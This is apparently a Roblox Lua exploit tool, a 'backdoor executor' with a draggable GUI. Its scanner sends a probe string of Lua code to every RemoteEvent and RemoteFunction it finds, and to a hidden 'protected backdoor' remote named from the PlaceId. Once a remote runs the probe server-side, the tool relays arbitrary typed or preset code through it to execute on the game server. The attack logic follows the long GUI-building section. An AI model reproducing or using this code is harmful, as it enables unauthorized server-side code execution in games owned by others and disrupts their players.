Status["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
Status["BorderColor3"] = Color3.new(0, 0, 0);
Status["BorderSizePixel"] = 0;
Status["Name"] = "Status";
Status["Size"] = UDim2.new(0, 392, 0, 162);
UICorner13["BottomLeftRadius"] = UDim.new(0, 20);
UICorner13["BottomRightRadius"] = UDim.new(0, 20);
UICorner13["TopLeftRadius"] = UDim.new(0, 20);
UICorner13["TopRightRadius"] = UDim.new(0, 20);
UIStroke11["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke11["Color"] = Color3.new(1, 1, 1);
TextLabel2["BackgroundColor3"] = Color3.new(1, 1, 1);
TextLabel2["BackgroundTransparency"] = 1;
TextLabel2["BorderColor3"] = Color3.new(0, 0, 0);
TextLabel2["BorderSizePixel"] = 0;
TextLabel2["FontFace"] = Font.new("rbxasset://fonts/families/Montserrat.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
TextLabel2["Position"] = UDim2.new(0, 11, 0, 6);
TextLabel2["Size"] = UDim2.new(0, 381, 0, 30);
TextLabel2["Text"] = "Status";
TextLabel2["TextColor3"] = Color3.new(1, 1, 1);
TextLabel2["TextSize"] = 30;
TextLabel2["TextXAlignment"] = Enum.TextXAlignment.Left;
StatusCircle["BackgroundColor3"] = Color3.new(1, 0.50196081399917603, 0.49803921580314636);
StatusCircle["BorderColor3"] = Color3.new(0, 0, 0);
StatusCircle["BorderSizePixel"] = 0;
StatusCircle["Name"] = "StatusCircle";
StatusCircle["Position"] = UDim2.new(0, 11, 0, 36);
StatusCircle["Size"] = UDim2.new(0, 20, 0, 20);
UICorner14["BottomLeftRadius"] = UDim.new(1, 1);
UICorner14["BottomRightRadius"] = UDim.new(1, 1);
UICorner14["TopLeftRadius"] = UDim.new(1, 1);
UICorner14["TopRightRadius"] = UDim.new(1, 1);
StatusText["BackgroundColor3"] = Color3.new(1, 1, 1);
StatusText["BackgroundTransparency"] = 1;
StatusText["BorderColor3"] = Color3.new(0, 0, 0);
StatusText["BorderSizePixel"] = 0;
StatusText["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
StatusText["Name"] = "StatusText";
StatusText["Position"] = UDim2.new(0, 25, 0, 0);
StatusText["Size"] = UDim2.new(0, 335, 0, 91);
StatusText["Text"] = "Not scanned.";
StatusText["TextColor3"] = Color3.new(1, 1, 1);
StatusText["TextSize"] = 20;
StatusText["TextWrapped"] = true;
StatusText["TextXAlignment"] = Enum.TextXAlignment.Left;
StatusText["TextYAlignment"] = Enum.TextYAlignment.Top;
OpenConsole["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
OpenConsole["BorderColor3"] = Color3.new(0, 0, 0);
OpenConsole["BorderSizePixel"] = 0;
OpenConsole["FontFace"] = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular, Enum.FontStyle.Normal);
OpenConsole["Name"] = "OpenConsole";
OpenConsole["Position"] = UDim2.new(0, 0, 0, 169);
OpenConsole["Size"] = UDim2.new(0, 392, 0, 42);
OpenConsole["Text"] = "Open Roblox Console";
OpenConsole["TextColor3"] = Color3.new(1, 1, 1);
OpenConsole["TextSize"] = 20;
UICorner15["BottomLeftRadius"] = UDim.new(0, 20);
UICorner15["BottomRightRadius"] = UDim.new(0, 20);
UICorner15["TopLeftRadius"] = UDim.new(0, 20);
UICorner15["TopRightRadius"] = UDim.new(0, 20);
UIStroke12["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke12["Color"] = Color3.new(1, 1, 1);
ImageLabel3["BackgroundColor3"] = Color3.new(1, 1, 1);
ImageLabel3["BackgroundTransparency"] = 1;
ImageLabel3["BorderColor3"] = Color3.new(0, 0, 0);
ImageLabel3["BorderSizePixel"] = 0;
ImageLabel3["Image"] = "rbxassetid://107380207681249";
ImageLabel3["ImageContent"] = Content.fromUri("rbxassetid://107380207681249");
ImageLabel3["Position"] = UDim2.new(0, 8, 0, 0);
ImageLabel3["Size"] = UDim2.new(0, 44, 0, 44);
MinimizeButton["AnchorPoint"] = Vector2.new(0.10000000149011612, 0.5);
MinimizeButton["BackgroundColor3"] = Color3.new(0.11764705926179886, 0.11764705926179886, 0.11764705926179886);
MinimizeButton["BorderColor3"] = Color3.new(0, 0, 0);
MinimizeButton["BorderSizePixel"] = 0;
MinimizeButton["Image"] = "rbxassetid://118026365011536";
MinimizeButton["ImageContent"] = Content.fromUri("rbxassetid://118026365011536");
MinimizeButton["Name"] = "MinimizeButton";
MinimizeButton["Position"] = UDim2.new(0.10000000149011612, 0, 0.5, 0);
MinimizeButton["Size"] = UDim2.new(0, 50, 0, 50);
MinimizeButton["ZIndex"] = 2;
UICorner16["BottomLeftRadius"] = UDim.new(1, 1);
UICorner16["BottomRightRadius"] = UDim.new(1, 1);
UICorner16["TopLeftRadius"] = UDim.new(1, 1);
UICorner16["TopRightRadius"] = UDim.new(1, 1);
UIStroke13["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;
UIStroke13["Color"] = Color3.new(1, 1, 1);
UIScale["Scale"] = 0.89999997615814209;
UIScale.Parent = ScreenGui;
LocalScript6.Parent = MinimizeButton;
LocalScript5.Parent = MinimizeButton;
UIStroke13.Parent = MinimizeButton;
UICorner16.Parent = MinimizeButton;
MinimizeButton.Parent = ScreenGui;
ImageLabel3.Parent = OpenConsole;
LocalScript4.Parent = OpenConsole;
UIStroke12.Parent = OpenConsole;
UICorner15.Parent = OpenConsole;
OpenConsole.Parent = Tab3;
StatusText.Parent = StatusCircle;
UICorner14.Parent = StatusCircle;
StatusCircle.Parent = Status;
TextLabel2.Parent = Status;
UIStroke11.Parent = Status;
UICorner13.Parent = Status;
Status.Parent = Tab3;
Tab3.Parent = Frame;
Tab3Button.Parent = Frame;
LocalScript3.Parent = CloseButton;
CloseButton.Parent = Frame;
UICorner12.Parent = Indicator;
Indicator.Parent = Frame;
NoResultsFound.Parent = Tab2;
UIPadding2.Parent = ScrollingFrame;
UIListLayout2.Parent = ScrollingFrame;
Divider.Parent = ExampleScript;
ScriptDescription.Parent = ExampleScript;
UIListLayout.Parent = ExampleScript;
UIStroke10.Parent = OpenInEditor;
UICorner11.Parent = OpenInEditor;
OpenInEditor.Parent = Buttons;
UIStroke9.Parent = ExecuteScript;
UICorner10.Parent = ExecuteScript;
ExecuteScript.Parent = Buttons;
Buttons.Parent = ExampleScript;
UIPadding.Parent = ExampleScript;
ScriptName.Parent = ExampleScript;
UIStroke8.Parent = ExampleScript;
UICorner9.Parent = ExampleScript;
ExampleScript.Parent = ScrollingFrame;
ScrollingFrame.Parent = Tab2;
ImageLabel2.Parent = TextBox2;
UIStroke7.Parent = TextBox2;
UICorner8.Parent = TextBox2;
TextBox2.Parent = Tab2;
Tab2.Parent = Frame;
Tab2Button.Parent = Frame;
Tab1Button.Parent = Frame;
UIStroke6.Parent = RespawnButton;
UICorner7.Parent = RespawnButton;
RespawnButton.Parent = Tab1;
UIStroke5.Parent = R6Button;
UICorner6.Parent = R6Button;
R6Button.Parent = Tab1;
UIStroke4.Parent = ClearButton;
UICorner5.Parent = ClearButton;
LocalScript2.Parent = ClearButton;
ClearButton.Parent = Tab1;
UIStroke3.Parent = ExecuteButton;
UICorner4.Parent = ExecuteButton;
ExecuteButton.Parent = Tab1;
UIStroke2.Parent = TextBox;
UICorner3.Parent = TextBox;
TextBox.Parent = Tab1;
Tab1.Parent = Frame;
ImageLabel.Parent = ScanButton;
UIStroke.Parent = ScanButton;
UICorner2.Parent = ScanButton;
ScanButton.Parent = Frame;
LocalScript.Parent = Frame;
TextLabel.Parent = Frame;
UICorner.Parent = Frame;
Frame.Parent = ScreenGui;
ScreenGui.Parent = game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui");
-- StarterGui.ScreenGui.Frame.LocalScript
task.spawn(function()
local script = LocalScript;
-- G2L_SCRIPT_BYTES:51
local Frame = script.Parent

Frame.Draggable = true
end);
-- StarterGui.ScreenGui.Frame.Tab1.ClearButton.LocalScript
task.spawn(function()
local script = LocalScript2;
-- G2L_SCRIPT_BYTES:170
local ClearButton = script.Parent
local Frame = ClearButton.Parent
local TextBox = Frame.TextBox

ClearButton.MouseButton1Click:Connect(function()
	TextBox.Text = ""
end)
end);
-- StarterGui.ScreenGui.Frame.CloseButton.LocalScript
task.spawn(function()
local script = LocalScript3;
-- G2L_SCRIPT_BYTES:175
local Button = script.Parent
local ScreenGui = script.Parent.Parent.Parent

Button.MouseButton1Click:Connect(function()
	ScreenGui:Destroy()
	env.BackdoorExecutor = false
end)
end);
-- StarterGui.ScreenGui.Frame.Tab3.OpenConsole.LocalScript
task.spawn(function()
local script = LocalScript4;
-- G2L_SCRIPT_BYTES:184
local StarterGui = cloneref(game:GetService("StarterGui"))
local Button = script.Parent

Button.MouseButton1Click:Connect(function()
	StarterGui:SetCore("DevConsoleVisible", true)
end)
end);
-- StarterGui.ScreenGui.MinimizeButton.LocalScript
task.spawn(function()
local script = LocalScript5;
-- G2L_SCRIPT_BYTES:295
local Button = script.Parent
local Frame = script.Parent.Parent.Frame

Button.MouseButton1Click:Connect(function()
	if Frame.Visible then
	Frame.Visible = false
	Button.Image = "rbxassetid://111774323017047"
	else
    Frame.Visible = true
	Button.Image = "rbxassetid://118026365011536"
	end
end)
end);
-- StarterGui.ScreenGui.MinimizeButton.LocalScript
task.spawn(function()
local script = LocalScript6;
-- G2L_SCRIPT_BYTES:53
local Button = script.Parent

Button.Draggable = true
end);

-- Functions & Variables
local Players = cloneref(game:GetService("Players"))
local ReplicatedStorage = cloneref(game:GetService("ReplicatedStorage"))

local LocalPlayer = Players.LocalPlayer

local scanning = false
local scanned = false
local backdoor = nil
local code = nil
local alphabet = {'a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z','A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z'}

function generateName(lenght)
	local text=''
	for i=1,lenght do
		text=text..alphabet[math.random(1,#alphabet)]
	end
	return text
end

function setStatusCircle(color)
	if not color then return end
	if StatusCircle then
		StatusCircle.BackgroundColor3 = color
	end
end

function setStatusText(text)
	if not text then return end
	if StatusText then
		StatusText.Text = tostring(text)
	end
end

function runRemote(remote, data)
    if remote:IsA('RemoteEvent') then
        remote:FireServer(data)

    elseif remote:IsA('RemoteFunction') then
        task.spawn(function()
            remote:InvokeServer(data)
        end)
    end
end

-- Backdoor scanner credits: LALOL HUB
function findRemote()
if scanning then notify('Already scanning.') return end
scanning = true

local timee = os.clock()
local remotes = {}

notify('Scanning...')

setStatusCircle(Color3.fromRGB(255, 255, 153))
setStatusText('Scanning...')

-- Protected Backdoor  
local protected_backdoor = ReplicatedStorage:FindFirstChild(  
    'lh' .. game.PlaceId / 6666 * 1337 * game.PlaceId  
)  

if protected_backdoor and protected_backdoor:IsA('RemoteFunction') then  
    while true do  
        code = generateName(math.random(12, 30))  

        if not remotes[code] then  
            break  
        end  
    end  

    spawn(function()  
        protected_backdoor:InvokeServer(  
        "a=Instance.new('Model',workspace)a.Name='" .. code .. "'"  
        )  
    end)  

    remotes[code] = protected_backdoor  
end  

-- Remote Scanner  
for i, remote in game:GetDescendants() do  

    -- Validation Checker  
    if not remote:IsA('RemoteEvent') then  
        if not remote:IsA('RemoteFunction') then  
            continue  
        end  
    end  

    -- RobloxReplicatedStorage  
    if string.split(remote:GetFullName(), '.')[1] == 'RobloxReplicatedStorage' then  
        continue  
    end  

    if remote.Parent == ReplicatedStorage  
        or remote.Parent.Parent == ReplicatedStorage  
        or remote.Parent.Parent.Parent == ReplicatedStorage then  

        -- ADONIS Anti-Exploit  
        if remote:FindFirstChild('__FUNCTION') or remote.Name == '__FUNCTION' then  
            continue  
        end  

        -- HD Admin  
        if remote.Parent.Parent.Name == 'HDAdminClient'  
            and remote.Parent.Name == 'Signals' then  
            continue  
        end  

        -- Chat Events  
        if remote.Parent.Name == 'DefaultChatSystemChatEvents' then  
            continue  
        end  
    end  

    -- Backdoor Sender  
    while true do  
        code = generateName(math.random(12, 30))  

        if not remotes[code] then  
            break  
        end  
    end  

    runRemote(  
        remote,  
        "a=Instance.new('Model',workspace)a.Name='" .. code .. "'"  
    )  

    remotes[code] = remote  
end  

-- Backdoor Checker  
for i = 1, 100 do  

    for i, remote in remotes do  
        local code = i  

        if workspace:FindFirstChild(code) then  

            notify('Backdoor found! ' .. os.clock() - timee .. 's')  

            backdoor = remote
            
            setStatusCircle(Color3.fromRGB(152, 251, 152))
            setStatusText('Backdoor found: ' .. backdoor:GetFullName())
            
            scanned = true
            scanning = false

            return true  
        end  
    end  

    task.wait()  
end  

notify('No backdoor found.')

setStatusCircle(Color3.fromRGB(255, 153, 153))
setStatusText('No backdoor found.')

scanned = true  
scanning = false
return false
end

function execute(code)
    if not code then return end
	if not scanned then notify('Scan first.') return end
	if backdoor then
		runRemote(backdoor, tostring(code))
	else
		notify('This game does not contain backdoors.')
	end
end

-- Tab Switching & Indicator
local function setTab(tabIndex)
	if tabIndex == 1 then
		Tab1.Visible = true
		Tab2.Visible = false
		Tab3.Visible = false
		Indicator.Position = UDim2.new(0, 0, 0, Tab1Button.Position.Y.Offset)
		Indicator.Size = UDim2.new(0, Indicator.Size.X.Offset, 0, Tab1Button.Size.Y.Offset)
	elseif tabIndex == 2 then
		Tab2.Visible = true
		Tab1.Visible = false
		Tab3.Visible = false
		Indicator.Position = UDim2.new(0, 0, 0, Tab2Button.Position.Y.Offset)
		Indicator.Size = UDim2.new(0, Indicator.Size.X.Offset, 0, Tab2Button.Size.Y.Offset)
	elseif tabIndex == 3 then
		Tab3.Visible = true
		Tab1.Visible = false
		Tab2.Visible = false
		Indicator.Position = UDim2.new(0, 0, 0, Tab3Button.Position.Y.Offset)
		Indicator.Size = UDim2.new(0, Indicator.Size.X.Offset, 0, Tab3Button.Size.Y.Offset)
	end
end

Tab1Button.MouseButton1Click:Connect(function()
	setTab(1)
end)

Tab2Button.MouseButton1Click:Connect(function()
	setTab(2)
end)

Tab3Button.MouseButton1Click:Connect(function()
	setTab(3)
end)

setTab(1)

-- Script List & Search
local scripts = {}

local function updateNoResults()
	local query = string.lower(TextBox2.Text)
	local anyVisible = false

	for _, entry in ipairs(scripts) do
		local match = query == "" or string.find(string.lower(entry.name), query, 1, true) ~= nil
		entry.frame.Visible = match
		if match then
			anyVisible = true
		end
	end

	NoResultsFound.Visible = not anyVisible
end

function CreateScript(data)
    if not data or not data.Title or not data.Content then return end

    local scriptname = data.Title
    local scriptdescription = data.Description
    local content = data.Content

    local newFrame = ExampleScript:Clone()
    newFrame.Name = scriptname
    newFrame.Parent = ScrollingFrame
    newFrame.Visible = true

    local nameLabel = newFrame:FindFirstChild("ScriptName")
    if nameLabel then
        nameLabel.Text = scriptname
    end

    local divider = newFrame:FindFirstChild("Divider")
    if divider then
        divider.Visible = scriptdescription ~= nil
    end

    local descriptionLabel = newFrame:FindFirstChild("ScriptDescription")
    if descriptionLabel then
        descriptionLabel.Visible = scriptdescription ~= nil
        if scriptdescription then
            descriptionLabel.Text = scriptdescription
        end
    end

    local buttons = newFrame:FindFirstChild("Buttons")

    local execBtn = buttons and buttons:FindFirstChild("ExecuteScript")
    if execBtn then
        execBtn.MouseButton1Click:Connect(function()
            execute(content)
        end)
    end

    local openBtn = buttons and buttons:FindFirstChild("OpenInEditor")
    if openBtn then
        openBtn.MouseButton1Click:Connect(function()
            TextBox.Text = content
            setTab(1)
        end)
    end

    table.insert(scripts, {
        name = scriptname,
        description = scriptdescription,
        content = content,
        frame = newFrame
    })

    updateNoResults()
    return newFrame
end

function LoadScripts()
local Scripts = listfiles(Scripts_Folder)
for _, Script in ipairs(Scripts) do
if isfile(Script) then
local Script_Content = readfile(Script)
loadstring(Script_Content)()
end
end
end

TextBox2:GetPropertyChangedSignal("Text"):Connect(updateNoResults)
updateNoResults()

ExecuteButton.MouseButton1Click:Connect(function()
execute(TextBox.Text)
end)

ScanButton.MouseButton1Click:Connect(function()
if scanned then notify('Already scanned.') return end
findRemote()
end)

R6Button.MouseButton1Click:Connect(function()
execute([[
local function change_rig_type(player: Player, rig_type: string)
    if rig_type == "R6" then
        rig_type = Enum.HumanoidRigType.R6
    elseif rig_type == "R15" then
        rig_type = Enum.HumanoidRigType.R15
    end

    local humanoid_description =
        game.Players:GetHumanoidDescriptionFromUserId(
            player.CharacterAppearanceId
        )

    local new_rig =
        game.Players:CreateHumanoidModelFromDescription(
            humanoid_description,
            rig_type
        )

    new_rig:SetPrimaryPartCFrame(
        player.Character.PrimaryPart.CFrame
    )

    new_rig.Name = player.Name
    player.Character = new_rig
    new_rig.Parent = workspace
end

change_rig_type(game.Players.]] .. LocalPlayer.Name .. [[, "R6")
]])
end)

RespawnButton.MouseButton1Click:Connect(function()
execute([[game.Players.]] .. LocalPlayer.Name .. [[:LoadCharacterAsync()]])
end)

-- Scripts
LoadScripts()

-- Init end
env.BackdoorExecutor = true

return ScreenGui, require;